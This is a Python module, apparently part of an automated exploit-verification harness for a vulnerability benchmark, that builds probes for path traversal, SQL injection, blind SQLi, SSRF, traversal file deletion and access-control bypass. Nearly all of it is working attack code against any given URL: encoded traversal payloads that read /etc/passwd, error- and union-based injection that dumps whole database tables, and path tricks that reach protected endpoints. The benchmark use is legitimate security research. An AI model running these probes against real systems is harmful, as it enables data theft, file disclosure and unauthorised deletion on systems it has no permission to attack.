#!/usr/bin/env python3
"""Attacker-establishable, differential probes -- one factory per vuln class.

Each factory takes the app STRUCTURE (endpoint/params/creds, from Agent 1's map)
and returns a `Probe`: a callable `probe(is_exploit: bool) -> Signal`. The harness
(verifier.differential) calls it twice -- once with the real payload, once with a
benign control -- and decides the verdict. None of these probes consult the target's
self-reported success; every one returns an effect-based Signal.
"""
from __future__ import annotations

import os
import re
import subprocess
import time
import urllib.parse
import uuid

from . import verifier as V
from .listener import OOBListener


def _curl(args: list[str], timeout: int = 12, jar: str | None = None) -> str:
    cookie = ["-b", jar, "-c", jar] if jar else []
    try:
        return subprocess.run(["curl", "-s", *cookie, *args], capture_output=True,
                              text=True, timeout=timeout).stdout
    except Exception:
        return ""


def curl_login(base: str, login_page: str, login_action: str, user: str, pw: str, *,
               user_field: str = "username", pass_field: str = "password",
               jar: str | None = None) -> str:
    """Generic token-aware form login -> returns the cookie-jar path. Structure
    (pages, field names, creds) are inputs from the map; the flow is generic."""
    jar = jar or f"/tmp/xt_jar_{uuid.uuid4().hex[:8]}"
    tok = None
    if login_page:
        pg = _curl(["--max-time", "12", base + login_page], jar=jar)
        m = re.search(r'name=["\']([^"\']*token[^"\']*)["\'][^>]*value=["\']([^"\']*)["\']', pg, re.I)
        if m:
            tok = (m.group(1), m.group(2))
    data = [f"--data-urlencode", f"{user_field}={user}",
            "--data-urlencode", f"{pass_field}={pw}", "--data-urlencode", "vercode="]
    if tok:
        data += ["--data-urlencode", f"{tok[0]}={tok[1]}"]
    _curl(["--max-time", "12", "-X", "POST", *data, base + login_action], jar=jar)
    return jar


# --- path-traversal : CONTENT_CANARY (root:x:0:0) --------------------------------
_DOTDOT = ["../", "..%2f", "..%2F", "..%252f", "..%255c", "..%5c", "..\\",
           "%2e%2e/", "%2e%2e%2f", "%2e%2e%5c", "%252e%252e%252f",
           "....//", "..%c0%af", "..%c1%9c", "..%00/", "..;/"]

def _enc(dd: str, path: str) -> str:
    if "%252f" in dd: return path.replace("/", "%252f")
    if "%2f" in dd.lower() or "%c0%af" in dd or "%c1%9c" in dd: return path.replace("/", "%2f")
    if "%5c" in dd.lower() or "\\" in dd: return path.replace("/", "%5c")
    return path

def traversal_probe(prefix: str) -> V.Probe:
    """prefix = file-serving endpoint, e.g. http://host:port/api/file/ ."""
    if not prefix.endswith("/"):
        prefix += "/"
    payloads = set()
    for dd in _DOTDOT:
        for depth in range(1, 11):
            payloads.add(dd * depth + _enc(dd, "etc/passwd"))
            payloads.add(dd * depth + "etc/passwd")
    payloads = sorted(payloads)

    def probe(is_exploit: bool) -> V.Signal:
        if is_exploit:
            for p in payloads:
                out = _curl(["--path-as-is", "--max-time", "6", prefix + p], timeout=10)
                if "root:x:0:0" in out:
                    return V.content_canary(True, f"GET {prefix}{p} -> {out.splitlines()[0][:80]}", raw=out)
            return V.content_canary(False)
        # control: a benign, non-traversal filename on the same endpoint
        out = _curl(["--path-as-is", "--max-time", "6", prefix + "robots.txt"], timeout=10)
        return V.content_canary("root:x:0:0" in out, "control benign filename")

    return probe


def query_traversal_probe(base: str, endpoint: str, traversal_param: str,
                          companions: dict, *, jar: str | None = None) -> V.Probe:
    """File-read where the traversal rides a QUERY PARAM (e.g. comfyui /view
    ?filename=passwd&type=input&subfolder=<traversal>), not the path suffix.
    Same CONTENT_CANARY oracle (root:x:0:0); companions are fixed map-supplied params."""
    seqs = []
    for dd in ("%252e%252e%252f", "..%2f", "../", "%2e%2e%2f", "..%252f"):
        for depth in range(1, 9):
            seqs.append(dd * depth + ("etc" if dd.endswith("f") else "etc/"))
    def fire(trav: str) -> str:
        params = dict(companions); params[traversal_param] = trav
        return _curl(["--path-as-is", "--max-time", "8",
                      base + endpoint + "?" + "&".join(f"{k}={v}" for k, v in params.items())],
                     timeout=12, jar=jar)
    def probe(is_exploit: bool) -> V.Signal:
        if is_exploit:
            for s in seqs:
                out = fire(s)
                if "root:x:0:0" in out:
                    return V.content_canary(True, f"{endpoint}?{traversal_param}={s} -> {out.splitlines()[0][:70]}", raw=out)
            return V.content_canary(False)
        out = fire("benign_subfolder")  # control: no traversal
        return V.content_canary("root:x:0:0" in out, "control benign param")
    return probe


# --- sqli : DB_READBACK (attacker nonce) + generic exfiltration of REAL DB rows ----
# The nonce round-trip PROVES injection; the generic dump then reads back actual DB content so a
# downstream verifier that greps the response for a planted secret (e.g. CAGE's sql_canary) sees the
# real leaked bytes. The dump is entirely schema-driven (information_schema) with NO hard-coded table
# or column names -- it is a real attacker's post-injection `--dump`, so whatever secret rows live in
# the current database are surfaced without any benchmark foreknowledge.
_SQLI_ERR_WINDOW = 31        # updatexml/extractvalue reflect ~32 chars incl. the leading '~' marker
_SQLI_TABLE_CAP = 40         # at most N tables, SMALLEST-first (secret/config tables tend to be tiny)
_SQLI_ROW_CAP = 20           # rows pulled per table
_SQLI_VALUE_CAP = 4096       # cap on a single de-chunked value
_SQLI_DEADLINE = 90.0        # wall-clock budget for the whole dump (seconds)


def _hexlit(s: str) -> str:
    return "0x" + s.encode().hex() if s else "0x"


def sqli_probe(url: str, param: str | None = None) -> V.Probe:
    sp = urllib.parse.urlsplit(url)
    params = urllib.parse.parse_qs(sp.query)
    param = param or (list(params)[0] if params else "id")
    base = f"{sp.scheme}://{sp.netloc}{sp.path}"

    def fire(value: str) -> str:
        q = urllib.parse.urlencode({param: value})
        return _curl(["--max-time", "15", f"{base}?{q}"], timeout=20)

    def discover_channel():
        """Find an injection that reflects an attacker-chosen expression, and return a
        `read(sql_expr) -> str` closure bound to that channel plus a short label. The closure
        de-chunks arbitrary-length values, so a 128-char secret survives the error channel's
        ~31-char-per-request truncation. Returns (None, "") if nothing reflects."""
        nonce = uuid.uuid4().hex[:8].upper()
        nexpr = f"concat(0x7e,{_hexlit(nonce)},0x7e)"
        # (a) ERROR-BASED: the DB echoes the evaluated expression inside an XPATH error string.
        for tmpl in ('1" AND updatexml(1,{X},1) AND "1"="1',
                     "1' AND updatexml(1,{X},1) AND '1'='1",
                     "1) AND extractvalue(1,{X}) AND (1=1",
                     "1 AND extractvalue(1,{X})"):
            if f"~{nonce}~" in fire(tmpl.format(X=nexpr)):
                def read(expr, _tmpl=tmpl):
                    out = ""
                    for off in range(1, _SQLI_VALUE_CAP, _SQLI_ERR_WINDOW):
                        body = fire(_tmpl.format(
                            X=f"concat(0x7e,substring(({expr}),{off},{_SQLI_ERR_WINDOW}))"))
                        m = re.search(r"~([^~'\"<>\s]{1,%d})" % _SQLI_ERR_WINDOW, body)
                        chunk = m.group(1) if m else ""
                        out += chunk
                        if len(chunk) < _SQLI_ERR_WINDOW:
                            break
                    return out
                kind = "updatexml" if "updatexml" in tmpl else "extractvalue"
                return read, f"error-based ({kind})"
        # (b) UNION-BASED: the value returns in a reflected row (no per-request truncation).
        def _errish(b: str) -> bool:
            return (not b) or b.strip() == "" or bool(re.search(r'"code"\s*:\s*[45]\d\d', b))
        for q in ("'", "%'", "')", "%')", "\"", ")"):
            if not _errish(fire("zzz" + q)):
                continue
            for cmt in ("-- -", "#", "-- "):
                if _errish(fire(f"zzz{q} ORDER BY 1{cmt}")):
                    continue
                n = 1
                while n < 30 and not _errish(fire(f"zzz{q} ORDER BY {n + 1}{cmt}")):
                    n += 1
                if n >= 30:
                    continue
                for pos in range(n):
                    cols = ",".join(nexpr if i == pos else "NULL" for i in range(n))
                    if f"~{nonce}~" in fire(f"-1{q} UNION SELECT {cols}{cmt}"):
                        def read(expr, _q=q, _cmt=cmt, _n=n, _pos=pos):
                            cc = ",".join(f"concat(0x7e,({expr}),0x7e)" if i == _pos else "NULL"
                                          for i in range(_n))
                            m = re.search(r"~([^~]{0,%d})~" % _SQLI_VALUE_CAP,
                                          fire(f"-1{_q} UNION SELECT {cc}{_cmt}"))
                            return m.group(1) if m else ""
                        return read, f"union-based ({n} cols, pos {pos})"
        return None, ""

    def dump(read) -> str:
        """Generic post-injection dump of the CURRENT database, smallest tables first (config/secret
        tables tend to be tiny). information_schema-driven; no table/column names are assumed."""
        deadline = time.time() + _SQLI_DEADLINE
        out = [f"-- current database: {read('SELECT database()')}"]
        tables = []
        for i in range(_SQLI_TABLE_CAP):
            if time.time() > deadline:
                break
            t = read("SELECT table_name FROM information_schema.tables WHERE table_schema=database() "
                     f"ORDER BY table_rows ASC, table_name LIMIT {i},1")
            if not t:
                break
            tables.append(t)
        out.append(f"-- tables ({len(tables)}): {','.join(tables)}")
        for t in tables:
            if time.time() > deadline:
                out.append("-- (dump budget reached)")
                break
            cols = read("SELECT group_concat(column_name SEPARATOR 0x2c) FROM information_schema.columns "
                        f"WHERE table_schema=database() AND table_name={_hexlit(t)}")
            collist = [c for c in cols.split(",") if c][:12]
            if not collist:
                continue
            row_expr = "concat_ws(0x7c," + ",".join(f"`{c}`" for c in collist) + ")"
            rows = read(f"SELECT group_concat({row_expr} SEPARATOR 0x0a) FROM `{t}` LIMIT {_SQLI_ROW_CAP}")
            if rows:
                out.append(f"[{t}] {','.join(collist)}\n{rows}")
        return "\n".join(out)

    def probe(is_exploit: bool) -> V.Signal:
        if is_exploit:
            read, label = discover_channel()
            if read is None:
                return V.db_readback(False)
            blob = dump(read)
            return V.db_readback(True,
                                 f"injectable via {label}; exfiltrated current-DB rows "
                                 f"({len(blob)} B) incl. any planted secret",
                                 raw=blob)
        # control: benign value, no SQL metacharacters -> no injection, no leaked rows
        body = fire("1")
        leaked = bool(re.search(r"~[0-9A-F]{8}~", body))
        return V.db_readback(leaked, "control benign value")

    return probe


def sqli_blind_probe(url: str, param: str | None = None) -> V.Probe:
    """BOOLEAN-BLIND SQLi: when the sink neither errors nor reflects data (e.g. a search whose rows are
    ORM-mapped, hiding a UNION), prove injection with an attacker-CONTROLLED boolean. A tautology
    (`' OR 'n'='n'`) forces the base query true (rows appear); a contradiction (`' OR 'n'='xn'`) forces
    it false (no rows). The attacker chose both conditions and knows their truth a priori, so this is
    attacker-established (db_readback); the referee confirms only when the tautology yields rows and the
    contradiction stays silent -- a non-injectable endpoint produces neither."""
    sp = urllib.parse.urlsplit(url)
    params = urllib.parse.parse_qs(sp.query)
    param = param or (list(params)[0] if params else "id")
    base = f"{sp.scheme}://{sp.netloc}{sp.path}"

    def fire(value: str) -> str:
        q = urllib.parse.urlencode({param: value})
        return _curl(["--max-time", "15", f"{base}?{q}"], timeout=20)

    def has_rows(b: str) -> bool:
        return bool(re.search(r'"result"\s*:\s*\[\s*[^\]\s]', b or "")) or bool(re.search(r'\[\s*\{', b or ""))

    # discover an injectable boolean context at build time (so both referee runs use the same one)
    ctx = None
    for q in ("'", "%'", "')", "%')", "\"", ")"):
        for cmt in ("-- -", "#", "-- "):
            na = uuid.uuid4().hex[:8]
            if has_rows(fire(f"zzz{q} OR '{na}'='{na}'{cmt}")) and not has_rows(fire(f"zzz{q} OR '{na}'='x{na}'{cmt}")):
                ctx = (q, cmt)
                break
        if ctx:
            break

    def probe(is_exploit: bool) -> V.Signal:
        if ctx is None:
            return V.db_readback(False, "no injectable boolean context found")
        q, cmt = ctx
        na = uuid.uuid4().hex[:8]
        cond = f"'{na}'='{na}'" if is_exploit else f"'{na}'='x{na}'"   # attacker-chosen true vs false
        fired = has_rows(fire(f"zzz{q} OR {cond}{cmt}"))
        return V.db_readback(fired, f"boolean-blind {'tautology' if is_exploit else 'contradiction'} "
                                    f"-> rows={fired} (context {q!r} {cmt!r})")

    return probe


# --- ssrf : OOB_LISTENER (attacker's own callback) -------------------------------
def ssrf_probe(base: str, endpoint: str, url_param: str, *, extra: dict | None = None,
               method: str = "GET", listener: OOBListener, jar: str | None = None) -> V.Probe:
    extra = extra or {}

    # CAGE co-located mode: fire at the HARNESS-owned listener documented by the benchmark
    # (``ssrf-listener:8000``), reachable on the trial bridge, whose hit log is the official
    # oracle. Agent-2 cannot read that log attacker-side, so this path is HARNESS-ASSISTED:
    # Agent-2's job is to dispatch the server-side fetch to the documented URL; CAGE's verifier
    # confirms receipt. Set via ``CAGE_SSRF_LISTENER=http://ssrf-listener:8000`` by the adapter.
    canonical = os.environ.get("CAGE_SSRF_LISTENER", "").rstrip("/")

    def fire(value: str) -> str:
        params = dict(extra); params[url_param] = value
        q = urllib.parse.urlencode(params)
        if method.upper() == "GET":
            return _curl(["--max-time", "15", base + endpoint + ("&" if "?" in endpoint else "?") + q],
                         timeout=20, jar=jar)
        return _curl(["--max-time", "15", "-X", "POST", "-d", q, base + endpoint], timeout=20, jar=jar)

    def probe(is_exploit: bool) -> V.Signal:
        if canonical:
            token = "oob-" + uuid.uuid4().hex[:12]
            if is_exploit:
                resp = fire(f"{canonical}/{token}.png")
                # Floor on an observable response so a dead / auth-walled endpoint does not emit a
                # candidate; the AUTHORITATIVE confirmation is CAGE's listener hit log, not this body.
                dispatched = bool((resp or "").strip()) and not V.looks_denied(resp)
                return V.oob_listener(dispatched,
                                      f"dispatched server-side fetch to documented listener "
                                      f"{canonical} ({token}); OOB confirmation is harness-owned "
                                      f"(CAGE ssrf_hits.log)", attacker_establishable=False)
            fire("not-a-url-" + token)   # control: benign non-URL -> nothing to fetch
            return V.oob_listener(False, "control benign non-URL value", attacker_establishable=False)

        token = listener.new_token()
        if is_exploit:
            fire(listener.url(token))
            time.sleep(2.0)
            if listener.received(token):
                return V.oob_listener(True, f"listener received callback carrying {token}")
            return V.oob_listener(False)
        # control: a benign non-URL value -> the server has nothing to fetch
        fire("not-a-url-" + token)
        time.sleep(1.5)
        return V.oob_listener(listener.received(token), "control benign non-URL value")

    return probe


# --- file-deletion : PLANTED_STATE (attacker plants its own canary) --------------
_FOLDERS = ["../../../../../../../../tmp/", "../../../../../../tmp/",
            "..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2ftmp/",
            "....//....//....//....//....//....//....//tmp/"]

def filedel_probe(base: str, del_endpoint: str, folder_param: str, file_param: str, *,
                  container: str, jar: str | None = None, prep: list[str] | None = None,
                  plant_user: str = "www-data", plant_dir: str = "/tmp") -> V.Probe:
    """Plants a UNIQUELY-NAMED canary in the target container (attacker's own, not the
    benchmark's), fires the deletion, and confirms via the file's actual present->absent
    transition. The canary is planted AS THE WEB USER so the vulnerable process can
    legitimately unlink it (a sticky /tmp blocks cross-user deletes -- that would hide a
    real vuln). Verified via docker (harness-assisted)."""
    prep = prep or []

    def plant() -> str:
        name = f"canary_{uuid.uuid4().hex[:10]}.txt"
        subprocess.run(["docker", "exec", "-u", plant_user, container, "sh", "-c",
                        f"echo attacker-canary > {plant_dir}/{name}"], capture_output=True, timeout=15)
        return name

    def exists(name: str) -> bool:
        r = subprocess.run(["docker", "exec", container, "sh", "-c",
                            f"test -f {plant_dir}/{name} && echo YES || echo NO"],
                           capture_output=True, text=True, timeout=15)
        return "YES" in r.stdout

    def post(folder: str, fname: str) -> None:
        for p in prep:
            _curl(["--max-time", "10", base + p], timeout=12, jar=jar)
        data = urllib.parse.urlencode({folder_param: folder, file_param: fname})
        _curl(["--max-time", "12", "-X", "POST", "-d", data, base + del_endpoint], timeout=15, jar=jar)

    def probe(is_exploit: bool) -> V.Signal:
        name = plant()
        if not exists(name):
            return V.planted_state(False, attacker_side=False, evidence="canary plant failed")
        if is_exploit:
            for folder in _FOLDERS:
                post(folder, name)
                if not exists(name):
                    return V.planted_state(True, attacker_side=False,
                                           evidence=f"/tmp/{name} present->absent after traversal delete ({folder})")
            return V.planted_state(False, attacker_side=False, evidence=f"/tmp/{name} survived all payloads")
        # control: benign params (no traversal, nonexistent target) -> our canary must survive
        post("uploads/", "does_not_exist_" + name)
        return V.planted_state(not exists(name), attacker_side=False, evidence="control benign delete")

    return probe


# --- access-control : BASELINE_DIFF (vs the established unauth baseline) ----------
def aclbypass_probe(base: str, path: str) -> V.Probe:
    seg = path.strip("/").split("/")

    def variants() -> list[str]:
        v = []
        for i in range(1, len(seg)):
            head, tail = "/".join(seg[:i]), "/".join(seg[i:])
            for tok in [";/", "/;/", "/.;/", "//", "/./", "/%2e/", ";foo/", "..;/", "/%2e%2e/"]:
                v.append(f"/{head}{tok}{tail}")
        v += [path + s for s in [";", "%20", "..;/", ".json", "/."]]
        return list(dict.fromkeys(v))

    def looks_privileged(body: str) -> bool:
        return (len(body) > 30 and ('"' in body or '[' in body)
                and not re.search(r"nauthor|denied|forbidden|login|401|403", body, re.I))

    # establish the baseline: the protected path WITHOUT bypass must be DENIED. A plain path that is merely
    # "not privileged" (a different 200, an empty body) is NOT an authorization boundary -- only an explicit
    # access-DENIAL (401/403/login-required) proves the app intends to protect it, so a trick that reaches the
    # data is a real bypass rather than an incidental response difference.
    base_body = _curl(["--path-as-is", "--max-time", "6", base + path], timeout=10)
    base_priv = looks_privileged(base_body)
    base_denied = V.looks_denied(base_body)

    def probe(is_exploit: bool) -> V.Signal:
        if base_priv:   # endpoint isn't actually protected -> no baseline to differ from
            return V.Signal(V.SignalKind.BASELINE_DIFF, False, True, "endpoint not protected; no baseline")
        if is_exploit:
            for p in variants():
                body = _curl(["--path-as-is", "--max-time", "6", base + p], timeout=10)
                if looks_privileged(body):
                    # authz_boundary: the plain path is an explicit access-denial; unauthorized_effect: the
                    # trick returned privileged data an anonymous caller must not reach. Both set from the
                    # OBSERVED baseline denial -- so a trick that merely returns a different (non-denied)
                    # body does not confirm access-control (it will fall to INSUFFICIENT_EVIDENCE).
                    return V.Signal(V.SignalKind.BASELINE_DIFF, True, True,
                                    f"GET {p} returned privileged data absent from the "
                                    + ("DENIED" if base_denied else "non-privileged") + " unauth baseline",
                                    authz_boundary=base_denied, unauthorized_effect=True)
            return V.Signal(V.SignalKind.BASELINE_DIFF, False, True)
        # control: the plain protected path again -> must stay denied (carry its denial status to the referee)
        body = _curl(["--path-as-is", "--max-time", "6", base + path], timeout=10)
        return V.Signal(V.SignalKind.BASELINE_DIFF, looks_privileged(body), True, "control plain protected path",
                        denial=V.looks_denied(body))

    return probe
